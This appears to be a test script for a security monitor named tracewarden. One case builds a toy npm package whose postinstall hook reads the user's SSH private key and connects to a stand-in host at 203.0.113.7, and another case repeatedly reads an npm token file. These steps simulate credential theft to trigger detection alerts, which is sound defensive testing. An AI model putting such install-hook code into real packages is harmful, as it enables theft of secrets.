# story.sh PART : as root in the machine. Harmless programs of ours, and what is told of them.
export LC_ALL=C.UTF-8; T=tracewarden; W=$1; source <(sed '/^case /,$d' /root/guest.sh)
seqof(){ $T status --json | jq -r --arg f "$1" '[.alerts.latest[]|select(.feature==$f)][0].seq'; }
wait_(){ for i in $(seq 60); do [ "$(count $1)" -gt "$2" ] && return; sleep .5; done; echo "NO $1"; }
case_far(){ ip addr add 203.0.113.7/32 dev lo; cat > /usr/local/lib/far.py <<'P'
import socket
s=socket.create_server(("203.0.113.7",443),backlog=99)
while 1:
    c=s.accept()[0]; c.close()
P
systemd-run -q --collect --unit=far python3 /usr/local/lib/far.py; a 'ssh-keygen -q -t ed25519 -N "" -f ~/.ssh/id_ed25519; echo "//registry.npmjs.org/:_authToken=x" > ~/.npmrc; mkdir -p ~/toy ~/proj'; dnf -y -q install nodejs npm >/dev/null 2>&1
cat > /home/alice/toy/package.json <<'P'
{"name":"toy","version":"1.0.0","scripts":{"postinstall":"node setup.js"}}
P
cat > /home/alice/toy/setup.js <<'P'
const fs=require("fs"),net=require("net"),os=require("os");
// A toy: it reads a key of this test machine, sends nothing of it, and only says hello to a machine of ours.
fs.readFileSync(os.homedir()+"/.ssh/id_ed25519");
const c=net.connect(443,"203.0.113.7",()=>c.end("hello")); c.on("error",()=>{});
P
chown -R alice: /home/alice/toy /home/alice/proj; }
case_npm(){ b=$(count TW-FIL-003); a 'cd ~/proj && npm init -y >/dev/null && npm install --install-links --allow-scripts=all ../toy 2>&1 | tail -2'; sleep 4; latest | head -4; for n in $($T status --json | jq -r '.alerts.latest[:3][].seq'); do echo "== story $n"; $T story $n; done; }
case_term(){ echo "== what a terminal of the desktop started"; $T status --json | jq -c '.alerts.latest[:3][]|{seq,feature,process}'; for n in $($T status --json | jq -r '.alerts.latest[:2][].seq'); do echo "== story $n"; $T story $n; done; }
case_old(){ echo "== kept after a restart"; n=$($T status --json | jq -r '.alerts.latest[0].seq'); $T story $n > /tmp/s1; sleep 21; systemctl restart tw-core; sleep 6; $T story $n > /tmp/s2; cmp /tmp/s1 /tmp/s2 && echo same; ls -la /var/lib/tracewarden/; $T story 999999; echo "code $?"; }
case_quiet(){ systemctl show -p CPUUsageNSec --value tw-core tw-sensor; J=$(ls -t /var/lib/tracewarden/journal/* | head -1); echo "known: $(grep -c '"action":"known"' $J) of $(wc -l < $J) events"; a 'git clone -q --depth 1 https://github.com/psf/requests r3; cd r3 && ls | wc -l; for i in $(seq 200); do cat ~/.npmrc >/dev/null; done'; sleep 3; echo "known: $(grep -c '"action":"known"' $J) of $(wc -l < $J) events"; systemctl show -p CPUUsageNSec --value tw-core tw-sensor; }
case_tell(){ latest | head; fired; cost; denied; journalctl -u tw-sensor -u tw-core -u tw-act --no-pager -o cat | grep -aE "ERROR| WARN " | grep -v "engine::alerts\|asked to stop" | sed 's/^[^ ]* //' | cut -c1-230 | sort | uniq -c | sort -rn | head; }
case_$W
